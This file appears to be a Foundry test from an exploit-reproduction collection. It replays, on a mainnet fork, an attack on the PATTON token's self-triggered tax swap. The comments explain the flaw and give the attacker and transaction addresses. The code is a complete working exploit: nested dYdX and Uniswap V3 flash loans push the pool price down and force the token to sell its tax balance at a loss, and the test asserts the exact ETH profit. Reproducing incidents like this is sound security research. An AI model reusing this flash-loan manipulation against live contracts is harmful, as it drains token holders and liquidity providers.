// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~0.94 ETH (the attacker's profit; the token's tax wallet was paid 3.98 WETH where 5.63 WETH was due at the undistorted price)
// Attacker : https://etherscan.io/address/0xace654c7f31a87088dbe11ea00c7bced90001337
// Attack Contract : https://etherscan.io/address/0xc099049e785416288f77da7aa56800fd3d94e04e
// Vulnerable Contract : https://etherscan.io/address/0x2a961d752eaa791cbff05991e4613290aec0d9ac
// Attack Tx : https://etherscan.io/tx/0xc3c85fa59065263409ae8e1e7fff454cbbe4c7f377bf3c072eea00697045fb3a

// @Info
// Vulnerable Contract Code : https://etherscan.io/address/0x2a961d752eaa791cbff05991e4613290aec0d9ac#code (PATTON, 9 decimals, owner renounced)
// PATTON/WETH Uniswap V2 pair : https://etherscan.io/address/0x5fb71b76a6725a5021fed3766478199804c21da8
// PATTON/WETH Uniswap V3 1% pool : https://etherscan.io/address/0x44fd09ccfcbccae80e23a4a2236b101087d55a18
// Not the Patton token that was rug-pulled on 2024-05-13 (26.6K USD per PeckShield and SlowMist, dumper 0xB23b...9885
// selling 1.2382e14 PATTON): that is a different contract with the same name, since this token's whole supply is 4.2069e11.

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133111660093304855
//
// The token keeps its sell tax in its own balance and sells it for ETH from inside _transfer (swapTokensForEth, line 257
// of the verified source, minimum out 0 at line 288) when a transfer into the pair arrives while the balance is above
// _taxSwapThreshold (4.2e9 PATTON). Anyone can trigger it, and the sale is sized by the caller's transfer amount
// (min(amount, balance, _maxTaxSwap)). The attacker flash-borrows PATTON from the Uniswap V3 pool, sells most of it
// into the V2 pair (pair WETH 55.76 -> 46.50), moves the token's balance over the threshold, then sends 1.6e9 PATTON
// to the pair: inside that transfer the token sells 1.6e9 of its own PATTON into the already pushed pair for 3.98 WETH
// (5.63 WETH at the price before the first sale), and the attacker's own 1.6e9 PATTON then sell into the cheaper pair.
// The attacker buys PATTON back with ETH for the flash repayment, sells the rest on V3 and repays a dYdX flash loan of
// 1,337 WETH that wraps the sequence. The profit stays as ETH.
// Sizes: the attacker's parameters (4.2e9 threshold, 1.6e9 sell, 0.2e9 kept) and the +1337 wei are the attack
// transaction's; the rest follows. The profit equals the attack transaction's to the wei.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IWETH is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface ISolo {
    struct AccountInfo {
        address owner;
        uint256 number;
    }

    struct AssetAmount {
        bool sign;
        uint8 denomination;
        uint8 ref;
        uint256 value;
    }

    struct ActionArgs {
        uint8 actionType;
        uint256 accountId;
        AssetAmount amount;
        uint256 primaryMarketId;
        uint256 secondaryMarketId;
        address otherAddress;
        uint256 otherAccountId;
        bytes data;
    }

    function operate(AccountInfo[] calldata, ActionArgs[] calldata) external;
}

interface IV3Pool {
    function flash(address, uint256, uint256, bytes calldata) external;
}

interface ISwapRouter02 {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function swapExactTokensForTokens(uint256, uint256, address[] calldata, address) external payable returns (uint256);
    function swapTokensForExactTokens(uint256, uint256, address[] calldata, address) external payable returns (uint256);
    function exactInputSingle(ExactInputSingleParams calldata) external payable returns (uint256);
    function refundETH() external payable;
}

contract PATTON_exp is BaseTestWithBalanceLog {
    IERC20 constant PATTON = IERC20(0x2a961D752eAa791CBfF05991e4613290Aec0D9AC);
    IWETH constant WETH = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    ISolo constant SOLO = ISolo(0x1E0447b19BB6EcFdAe1e4AE1694b0C3659614e4e); // dYdX Solo Margin
    IV3Pool constant V3_POOL = IV3Pool(0x44fD09ccFcbCcae80E23A4a2236b101087D55a18); // PATTON/WETH 1%
    ISwapRouter02 constant ROUTER = ISwapRouter02(0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45);

    uint256 constant LOAN = 1337 ether; // dYdX charges 2 wei on top
    uint256 constant ETH_KEPT_BACK = 666 ether; // unwrapped to pay for the buy-back
    uint256 constant SWAP_THRESHOLD = 4.2e18; // the token's _taxSwapThreshold, 4.2e9 PATTON
    uint256 constant SELL_INTO_SWAP = 1.6e18; // sent to the pool to trigger the token's own sale
    uint256 constant KEEP = 0.2e18; // PATTON bought back on top of the repayment, sold on V3 at the end

    function setUp() public {
        vm.createSelectFork("mainnet", 19_856_589 - 1);
        fundingToken = address(0); // the profit is ETH
        vm.label(address(PATTON), "PATTON");
        vm.label(address(WETH), "WETH");
        vm.label(address(SOLO), "dYdX Solo Margin");
        vm.label(address(V3_POOL), "PATTON/WETH V3 1%");
        vm.label(address(ROUTER), "SwapRouter02");
    }

    function testExploit() public balanceLog {
        uint256 ethBefore = address(this).balance;

        ISolo.AccountInfo[] memory accounts = new ISolo.AccountInfo[](1);
        accounts[0] = ISolo.AccountInfo(address(this), 1);
        ISolo.ActionArgs[] memory actions = new ISolo.ActionArgs[](3);
        actions[0] = ISolo.ActionArgs(1, 0, ISolo.AssetAmount(false, 0, 0, LOAN), 0, 0, address(this), 0, "");
        actions[1] = ISolo.ActionArgs(8, 0, ISolo.AssetAmount(false, 0, 0, 0), 0, 0, address(this), 0, "");
        actions[2] = ISolo.ActionArgs(0, 0, ISolo.AssetAmount(true, 0, 0, LOAN + 2), 0, 0, address(this), 0, "");
        SOLO.operate(accounts, actions);

        uint256 profit = address(this).balance - ethBefore;
        emit log_named_decimal_uint("attacker ETH profit", profit, 18);
        assertEq(profit, 937_812_701_580_488_455);
    }

    // dYdX: called between the withdrawal and the deposit of the loan.
    function callFunction(address, ISolo.AccountInfo memory, bytes memory) external {
        WETH.withdraw(ETH_KEPT_BACK);
        PATTON.approve(address(ROUTER), type(uint256).max);
        V3_POOL.flash(address(this), PATTON.balanceOf(address(V3_POOL)), 0, "");

        // The flash loan is repaid: sell the rest of the PATTON on the same V3 pool.
        ROUTER.exactInputSingle(
            ISwapRouter02.ExactInputSingleParams(address(PATTON), address(WETH), 10_000, address(this), PATTON.balanceOf(address(this)), 0, 0)
        );

        // Wrap only what the repayment needs; the rest of the ETH is the profit.
        WETH.deposit{value: LOAN + 2 - WETH.balanceOf(address(this))}();
        WETH.approve(address(SOLO), LOAN + 2);
    }

    function uniswapV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        uint256 borrowed = PATTON.balanceOf(address(this));
        uint256 owed = borrowed + fee0;

        // 1. Sell most of the borrowed PATTON into the V2 pool, leaving what the rest of the sequence needs.
        uint256 topUp = SWAP_THRESHOLD - PATTON.balanceOf(address(PATTON)) + 1337; // puts the token's balance over its threshold
        route(address(PATTON), address(WETH));
        ROUTER.swapExactTokensForTokens(borrowed - SELL_INTO_SWAP - topUp, 0, path, address(this));

        // 2. Hand the token's balance over the threshold, then send 1.6e9 PATTON to the pool: the token sells 1.6e9 of
        // its own PATTON first (minimum out 0), the attacker's 1.6e9 sell after it.
        PATTON.transfer(address(PATTON), topUp);
        ROUTER.swapExactTokensForTokens(SELL_INTO_SWAP, 0, path, address(this));

        // 3. Buy PATTON back with ETH: the repayment plus a little to sell on V3.
        route(address(WETH), address(PATTON));
        ROUTER.swapTokensForExactTokens{value: ETH_KEPT_BACK}(owed + KEEP + fee0 - 1, ETH_KEPT_BACK, path, address(this));
        ROUTER.refundETH();
        PATTON.transfer(address(V3_POOL), owed);
    }

    address[] path;

    function route(address from, address to) internal {
        delete path;
        path.push(from);
        path.push(to);
    }

    receive() external payable {}
}
